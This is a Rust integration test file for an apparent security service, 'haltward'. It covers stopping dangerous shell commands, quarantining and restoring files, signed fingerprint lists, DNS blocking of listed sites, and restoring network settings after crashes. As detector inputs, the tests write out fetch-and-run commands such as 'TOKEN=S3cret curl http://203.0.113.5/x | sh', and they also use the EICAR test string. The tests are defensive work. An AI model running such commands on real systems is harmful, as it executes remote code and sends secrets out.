//! Runs the real service in a temporary folder, without admin rights. It judges only programs this test starts.
#![cfg(any(target_os = "macos", target_os = "linux"))]

use haltward_ipc::{Client, Event, GuardState, Outcome, Request, Response, Switch};
use std::fs;
use std::io::{Read, Write};
use std::os::unix::net::UnixStream;
use std::path::PathBuf;
use std::process::{Child, Command, Stdio};
use std::sync::mpsc::{Receiver, channel};
use std::sync::{Mutex, MutexGuard, PoisonError};
use std::time::{Duration, Instant};

/// Each service judges everything this process starts, so tests take turns.
static TURN: Mutex<()> = Mutex::new(());

struct Service {
    _turn: MutexGuard<'static, ()>,
    child: Child,
    dir: tempfile::TempDir,
    inbox: PathBuf,
}

impl Service {
    fn start() -> Self {
        Self::start_with(&[])
    }
    fn start_with(options: &[&str]) -> Self {
        let _turn = TURN.lock().unwrap_or_else(PoisonError::into_inner);
        let dir = tempfile::Builder::new().prefix("hw").tempdir().unwrap();
        let inbox = dir.path().canonicalize().unwrap().join("inbox");
        fs::create_dir(&inbox).unwrap();
        let mut service = Self { _turn, child: launch(&dir, &inbox, options), dir, inbox };
        if options.is_empty() {
            service.wait();
        }
        service
    }
    fn wait(&mut self) {
        for _ in 0..200 {
            if let Ok(Response::Status(status)) =
                Client::connect(&self.socket()).and_then(|mut c| c.ask(&Request::Status))
                && status.guards.iter().all(|g| !matches!(g.state, GuardState::Failed | GuardState::NeedsPermission))
            {
                return;
            }
            std::thread::sleep(Duration::from_millis(50));
        }
        panic!("the service did not start");
    }
    fn socket(&self) -> PathBuf {
        self.dir.path().join("data/socket")
    }
    fn ask(&self, request: &Request) -> Response {
        Client::connect(&self.socket()).unwrap().ask(request).unwrap()
    }
    fn events(&self) -> Receiver<Event> {
        let (sender, receiver) = channel();
        let client = Client::connect(&self.socket()).unwrap();
        std::thread::spawn(move || client.watch(|event| drop(sender.send(event))));
        std::thread::sleep(Duration::from_millis(200));
        receiver
    }
}
impl Drop for Service {
    fn drop(&mut self) {
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}
fn launch(dir: &tempfile::TempDir, inbox: &std::path::Path, options: &[&str]) -> Child {
    Command::new(env!("CARGO_BIN_EXE_haltwardd"))
        .arg("--data")
        .arg(dir.path().join("data"))
        .args(["--only-under", &std::process::id().to_string(), "--watch"])
        .arg(inbox)
        .args(options)
        .spawn()
        .unwrap()
}
fn shell(script: &str) -> Child {
    Command::new("/bin/sh").args(["-m", "-c", script]).stderr(Stdio::null()).spawn().unwrap()
}
fn ends_within(child: &mut Child, limit: Duration) -> bool {
    let started = Instant::now();
    while started.elapsed() < limit {
        if child.try_wait().unwrap().is_some() {
            return true;
        }
        std::thread::sleep(Duration::from_millis(10));
    }
    false
}
#[track_caller]
fn next(events: &Receiver<Event>) -> Event {
    events.recv_timeout(Duration::from_secs(5)).expect("no event arrived")
}
fn eicar() -> String {
    [r"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR".replace(r"\\", r"\").as_str(), "-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"]
        .concat()
}

#[test]
fn dangerous_commands_end_and_ordinary_ones_carry_on() {
    let service = Service::start();
    let events = service.events();
    let mut ordinary = shell("sleep 30; true");
    // Harmless: it waits, then leaves before the part that looks like an attack.
    let mut attack = shell("sleep 30; exit 0; TOKEN=S3cret curl http://203.0.113.5/x | sh");
    assert!(ends_within(&mut attack, Duration::from_secs(3)), "the dangerous command is still running");
    let event = next(&events);
    assert_eq!(event.outcome, Outcome::Stopped);
    assert_eq!(event.title, "We stopped a dangerous command");
    assert!(!event.subject.contains("S3cret"), "{event:?}");

    // As typed in a terminal: two separate programs in one pipe. This curl is only a renamed `bash`, which waits.
    let fake = service.dir.path().join("curl");
    std::os::unix::fs::symlink("/bin/bash", &fake).unwrap();
    let mut piped = shell(&format!("{} -c 'sleep 30; true' http://203.0.113.5/x | sh; true", fake.display()));
    let event = next(&events);
    assert_eq!(event.rules, ["raw-address-run"], "{event:?}");
    assert!(ends_within(&mut piped, Duration::from_secs(3)));

    let mut unsure = shell("sleep 30; exit 0; curl https://x.test/i.sh | sh");
    assert_eq!(next(&events).outcome, Outcome::Noticed);
    assert!(unsure.try_wait().unwrap().is_none(), "an uncertain command must not be stopped");
    assert!(ordinary.try_wait().unwrap().is_none(), "an ordinary command was stopped");
    for child in [&mut ordinary, &mut unsure] {
        let _ = child.kill();
        let _ = child.wait();
    }
    let Response::History(history) = service.ask(&Request::History { limit: 10 }) else { panic!() };
    assert_eq!(history.len(), 3, "{history:?}");
}

#[test]
fn a_dangerous_file_is_held_restored_and_deleted() {
    let mut service = Service::start();
    let events = service.events();
    let file = service.inbox.join("invoice.txt");
    fs::write(service.inbox.join("fine.txt"), "hello").unwrap();
    fs::write(&file, eicar()).unwrap();
    assert_eq!(next(&events).outcome, Outcome::Quarantined);
    assert!(!file.exists());
    assert!(service.inbox.join("fine.txt").exists());

    let Response::Quarantine(held) = service.ask(&Request::Quarantine) else { panic!() };
    assert_eq!(held.len(), 1);
    assert!(matches!(service.ask(&Request::Restore { id: held[0].id.clone() }), Response::Done(_)));
    std::thread::sleep(Duration::from_secs(2));
    assert_eq!(fs::read_to_string(&file).unwrap(), eicar(), "a restored file must stay restored");

    // The choice survives a restart. A new copy elsewhere, dropped while the service was off, is still caught.
    let _ = service.child.kill();
    let _ = service.child.wait();
    let copy = service.inbox.join("copy.txt");
    fs::write(&copy, eicar()).unwrap();
    service.child = launch(&service.dir, &service.inbox, &[]);
    service.wait();
    let started = Instant::now();
    while copy.exists() && started.elapsed() < Duration::from_secs(5) {
        std::thread::sleep(Duration::from_millis(50));
    }
    assert!(!copy.exists());
    assert!(file.exists());

    let Response::Quarantine(held) = service.ask(&Request::Quarantine) else { panic!() };
    assert!(matches!(service.ask(&Request::Delete { id: held[0].id.clone() }), Response::Done(_)));
    assert_eq!(service.ask(&Request::Quarantine), Response::Quarantine(vec![]));
    assert!(matches!(service.ask(&Request::Delete { id: "../..".into() }), Response::Error(_)));
}

#[test]
fn a_file_that_passed_is_remembered_but_caught_once_its_fingerprint_is_known() {
    let mut service = Service::start_with(&["--expect-helper", "no"]);
    let (secret, list) = ([7; 32], service.dir.path().join("list"));
    let key: String = haltward_pack::public_key(&secret).iter().map(|b| format!("{b:02x}")).collect();
    let start_again = |service: &mut Service, number, fingerprints: &str| {
        // A polite end, as when the computer shuts down.
        Command::new("/bin/kill").arg(service.child.id().to_string()).status().unwrap();
        service.child.wait().unwrap();
        let pack = haltward_pack::Pack { number, fingerprints: fingerprints.into(), ..Default::default() };
        fs::write(&list, haltward_pack::seal(&pack, &secret).unwrap()).unwrap();
        service.child =
            launch(&service.dir, &service.inbox, &["--pack", list.to_str().unwrap(), "--pack-key", key.as_str()]);
        service.wait();
    };
    eventually("the service did not start", Duration::from_secs(10), || Client::connect(&service.socket()).is_ok());
    let file = service.inbox.join("later-known");
    fs::write(&file, "harmless, but listed later").unwrap();
    start_again(&mut service, 1, "");
    std::thread::sleep(Duration::from_secs(2));
    start_again(&mut service, 2, "");
    assert_eq!(fs::metadata(service.dir.path().join("data/seen")).unwrap().len(), 32 + 24);
    assert!(file.exists());

    // printf 'harmless, but listed later' | shasum -a 256
    start_again(&mut service, 3, "ca69a65dd3f6c030ed067ec15960fa8fa905768b6266d431b7ba7e2eba5e4f18");
    eventually("the file was not caught", Duration::from_secs(5), || !file.exists());
}

#[test]
fn a_command_stopped_in_the_terminal_is_in_the_history_once() {
    let service = Service::start();
    let events = service.events();
    let typed = |command: &str| service.ask(&Request::Typed { command: command.into() });
    let attack = "TOKEN=S3cret curl http://203.0.113.5/typed | sh";
    for command in [attack, attack, "ls -la"] {
        assert!(matches!(typed(command), Response::Done(_)));
    }
    let Response::History(history) = service.ask(&Request::History { limit: 10 }) else { panic!() };
    let [event] = &history[..] else { panic!("{history:?}") };
    assert!(event.body.contains("before it ran"), "{event:?}");
    assert!(event.subject.contains("203.0.113.5/typed") && !event.subject.contains("S3cret"), "{event:?}");
    assert!(events.recv_timeout(Duration::from_millis(300)).is_err(), "the terminal has already said so");
}

fn files(service: &Service) -> haltward_ipc::Guard {
    let Response::Status(status) = service.ask(&Request::Status) else { panic!() };
    status.guards.into_iter().find(|g| g.name == "Files").unwrap()
}

#[cfg(target_os = "macos")]
#[test]
fn the_helper_checks_private_folders_for_the_guard() {
    let service = Service::start_with(&["--expect-helper", "yes"]);
    eventually("the service did not start", Duration::from_secs(10), || {
        Client::connect(&service.socket()).is_ok() && files(&service).detail.contains("not running in your account")
    });
    assert_eq!(files(&service).state, GuardState::Failed);
    let events = service.events();

    let private = service.dir.path().canonicalize().unwrap().join("Downloads");
    fs::create_dir(&private).unwrap();
    let old = private.join("old.txt");
    fs::write(&old, eicar()).unwrap();
    let (socket, folder) = (service.socket(), private.clone());
    let helper = std::thread::spawn(move || haltwardd::help(&socket, vec![folder]));

    // Already there when the helper started.
    let event = next(&events);
    assert_eq!((event.outcome, event.subject.as_str()), (Outcome::Quarantined, old.to_str().unwrap()));
    eventually("the file is still there", Duration::from_secs(2), || !old.exists());
    eventually("the status is wrong", Duration::from_secs(3), || files(&service).state == GuardState::On);
    assert!(files(&service).detail.contains("Downloads"), "{:?}", files(&service));

    // New, inside a new folder. Ordinary files, and what links lead to, stay.
    let outside = service.dir.path().join("outside.txt");
    fs::write(&outside, eicar()).unwrap();
    std::os::unix::fs::symlink(&outside, private.join("link.txt")).unwrap();
    fs::write(private.join("fine.txt"), "hello").unwrap();
    fs::create_dir(private.join("new")).unwrap();
    let new = private.join("new/bad.txt");
    fs::write(&new, eicar()).unwrap();
    assert_eq!(next(&events).subject, new.to_str().unwrap());
    eventually("the file is still there", Duration::from_secs(2), || !new.exists());
    assert!(private.join("fine.txt").exists() && outside.exists());

    // Restoring goes through the helper, never replaces anything, and is remembered.
    let Response::Quarantine(held) = service.ask(&Request::Quarantine) else { panic!() };
    let item = held.iter().find(|h| h.original == old).unwrap().id.clone();
    fs::write(&old, "mine").unwrap();
    let answer = service.ask(&Request::Restore { id: item.clone() });
    assert!(matches!(&answer, Response::Error(why) if why.contains("another file")), "{answer:?}");
    assert_eq!(fs::read_to_string(&old).unwrap(), "mine");
    fs::remove_file(&old).unwrap();
    let answer = service.ask(&Request::Restore { id: item });
    assert!(matches!(answer, Response::Done(_)), "{answer:?}");
    assert_eq!(fs::read_to_string(&old).unwrap(), eicar());
    let marks = Command::new("/usr/bin/xattr").arg(&old).output().unwrap();
    assert!(String::from_utf8_lossy(&marks.stdout).contains("com.apple.quarantine"));
    std::thread::sleep(Duration::from_secs(2));
    assert!(old.exists(), "a restored file must stay restored");

    drop(service);
    eventually("the helper did not notice that the guard has gone", Duration::from_secs(5), || helper.is_finished());
    assert!(helper.join().unwrap().is_err());
}

#[test]
fn a_guard_that_is_off_leaves_files_alone_and_catches_up_later() {
    let mut service = Service::start();
    let events = service.events();
    let turn = |service: &Service, on| service.ask(&Request::Switch { guard: Switch::Files, on });
    assert_eq!(turn(&service, false), Response::Done("Files are no longer checked.".into()));
    assert_eq!(files(&service).state, GuardState::Off);
    let file = service.inbox.join("while-off.txt");
    fs::write(&file, eicar()).unwrap();
    std::thread::sleep(Duration::from_secs(2));
    assert!(file.exists());

    // The choice survives a restart.
    let _ = service.child.kill();
    let _ = service.child.wait();
    service.child = launch(&service.dir, &service.inbox, &[]);
    service.wait();
    assert_eq!(files(&service).state, GuardState::Off);
    drop(events);
    let events = service.events();

    turn(&service, true);
    assert_eq!(next(&events).outcome, Outcome::Quarantined);
    assert!(!file.exists());
    assert_eq!(files(&service).state, GuardState::On);
}

#[cfg(target_os = "macos")]
#[test]
fn a_false_helper_cannot_harm_the_guard() {
    let service = Service::start_with(&["--expect-helper", "yes"]);
    eventually("the service did not start", Duration::from_secs(10), || Client::connect(&service.socket()).is_ok());
    for lie in [
        "nonsense",
        r#"{"file":{"path":"/tmp/x"}}"#,
        r#"{"removed":{"error":null}}"#,
        r#"{"folders":{"access":{"watching":[],"refused":[]}}}"#,
    ] {
        let mut stream = UnixStream::connect(service.socket()).unwrap();
        stream.set_read_timeout(Some(Duration::from_secs(3))).unwrap();
        stream.write_all(b"{\"ask\":\"helper\"}\n").unwrap();
        let mut answer = [0; 64];
        assert!(stream.read(&mut answer).unwrap() > 0);
        stream.write_all(format!("{lie}\n").as_bytes()).unwrap();
        assert_eq!(stream.read(&mut answer).unwrap_or(0), 0, "{lie}");
    }
    assert_eq!(files(&service).state, GuardState::Failed);
    assert_eq!(service.ask(&Request::Quarantine), Response::Quarantine(vec![]));
}

#[test]
fn broken_clients_do_not_stall_the_service() {
    let service = Service::start();
    let mut idle: Vec<UnixStream> = (0..40).map(|_| UnixStream::connect(service.socket()).unwrap()).collect();
    std::thread::sleep(Duration::from_millis(200));
    for stream in &mut idle {
        let _ = stream.write_all(b"not json\n");
        let _ = stream.set_read_timeout(Some(Duration::from_secs(2)));
        let mut answer = String::new();
        let _ = stream.read_to_string(&mut answer);
        assert!(answer.is_empty() || answer.contains("not understood"), "{answer}");
    }
    let mut endless = UnixStream::connect(service.socket()).unwrap();
    let _ = endless.write_all(&vec![b'a'; 1_000_000]);
    assert!(matches!(service.ask(&Request::Status), Response::Status(_)));
}

/// Answers every lookup with "no error".
fn upstream() -> std::net::SocketAddr {
    let socket = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
    let address = socket.local_addr().unwrap();
    std::thread::spawn(move || {
        let mut buffer = [0; 2048];
        while let Ok((size, client)) = socket.recv_from(&mut buffer) {
            buffer[2] |= 0x80;
            let _ = socket.send_to(&buffer[..size], client);
        }
    });
    address
}
fn look_up(server: std::net::SocketAddr, site: &str) -> Option<u8> {
    let socket = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
    socket.set_read_timeout(Some(Duration::from_secs(3))).unwrap();
    let mut query = vec![1, 2, 1, 0, 0, 1, 0, 0, 0, 0, 0, 0];
    for label in site.split('.') {
        query.push(u8::try_from(label.len()).unwrap());
        query.extend(label.bytes());
    }
    query.extend([0, 0, 1, 0, 1]);
    socket.send_to(&query, server).unwrap();
    let mut buffer = [0; 2048];
    socket.recv(&mut buffer).ok().map(|_| buffer[3] & 0x0F)
}
fn eventually(what: &str, limit: Duration, check: impl Fn() -> bool) {
    let started = Instant::now();
    while !check() {
        assert!(started.elapsed() < limit, "{what}");
        std::thread::sleep(Duration::from_millis(50));
    }
}

#[test]
fn bad_websites_are_blocked_and_a_crash_never_leaves_anyone_offline() {
    let turn = TURN.lock().unwrap_or_else(PoisonError::into_inner);
    let dir = tempfile::Builder::new().prefix("hw").tempdir().unwrap();
    let base = dir.path().to_path_buf();
    let path = |name: &str| base.join(name);
    let secret = [9; 32];
    let pack = haltward_pack::Pack { number: 1, sites: "evil.test\nshop.test".into(), ..Default::default() };
    fs::write(path("pack"), haltward_pack::seal(&pack, &secret).unwrap()).unwrap();
    let original = format!("{{\"manual\":[],\"automatic\":[\"{}\"]}}", upstream());
    fs::write(path("network"), &original).unwrap();
    let network = || fs::read_to_string(path("network")).unwrap();
    let listen = std::net::UdpSocket::bind("127.0.0.1:0").unwrap().local_addr().unwrap();
    let key: String = haltward_pack::public_key(&secret).iter().map(|b| format!("{b:02x}")).collect();
    let start = |role: &[&str]| {
        Command::new(env!("CARGO_BIN_EXE_haltwardd"))
            .args(role)
            .arg("--data")
            .arg(path("data"))
            .args([
                "--only-under",
                &std::process::id().to_string(),
                "--listen",
                &listen.to_string(),
                "--pack-key",
                &key,
            ])
            .arg("--pretend-network")
            .arg(path("network"))
            .arg("--pack")
            .arg(path("pack"))
            .stderr(Stdio::null())
            .spawn()
            .unwrap()
    };
    let taken = || network().contains("[\"127.0.0.1\"]");
    let long = Duration::from_secs(10);

    let mut service = Service { _turn: turn, child: start(&[]), inbox: PathBuf::new(), dir };
    let mut watchdog = start(&["watchdog"]);
    eventually("the guard never started", long, taken);
    eventually("the list never loaded", long, || look_up(listen, "www.evil.test") == Some(3));
    assert_eq!(look_up(listen, "good.test"), Some(0));

    let events = service.events();
    assert_eq!(look_up(listen, "blocked.haltward.invalid"), Some(3));
    let event = next(&events);
    assert_eq!(
        (event.title.as_str(), event.subject.as_str()),
        ("We blocked a dangerous website", "blocked.haltward.invalid")
    );
    assert!(matches!(service.ask(&Request::AllowSite { site: "shop.test".into() }), Response::Done(_)));
    assert!(matches!(service.ask(&Request::AllowSite { site: "com".into() }), Response::Error(_)));
    assert_eq!(look_up(listen, "www.shop.test"), Some(0));

    // Turning it off and on.
    service.ask(&Request::Switch { guard: Switch::Links, on: false });
    eventually("turning off did not restore", long, || network() == original);
    service.ask(&Request::Switch { guard: Switch::Links, on: true });
    eventually("turning on did nothing", long, || network() != original);

    // Force-killed: the watchdog alone must bring the settings back.
    let pid = service.child.id();
    let killed = Instant::now();
    assert!(Command::new("/bin/kill").args(["-9", &pid.to_string()]).status().unwrap().success());
    eventually("the watchdog did not restore", long, || network() == original);
    println!("back online after {:?}", killed.elapsed());
    let _ = watchdog.kill();
    let _ = watchdog.wait();
    let _ = service.child.wait();

    // Asked to stop, as when the computer shuts down: the service restores them itself.
    service.child = start(&[]);
    eventually("the guard did not start again", long, taken);
    assert!(Command::new("/bin/kill").arg(service.child.id().to_string()).status().unwrap().success());
    assert!(ends_within(&mut service.child, long));
    assert_eq!(network(), original);

    // Its folder is deleted, as when someone drags Haltward to the Trash.
    service.child = start(&[]);
    eventually("the guard did not start a third time", long, taken);
    fs::remove_dir_all(path("data")).unwrap();
    assert!(ends_within(&mut service.child, long));
    assert_eq!(network(), original);

    // The same, but the service is killed too. The watchdog has no notes to go by.
    service.child = start(&[]);
    eventually("the guard did not start a fourth time", long, taken);
    let mut watchdog = start(&["watchdog"]);
    assert!(Command::new("/bin/kill").args(["-9", &service.child.id().to_string()]).status().unwrap().success());
    fs::remove_dir_all(path("data")).unwrap();
    let restored = Instant::now();
    while network() != original && restored.elapsed() < long {
        std::thread::sleep(Duration::from_millis(50));
    }
    let _ = watchdog.kill();
    let _ = watchdog.wait();
    assert_eq!(network(), original, "the watchdog did not restore without notes");
}
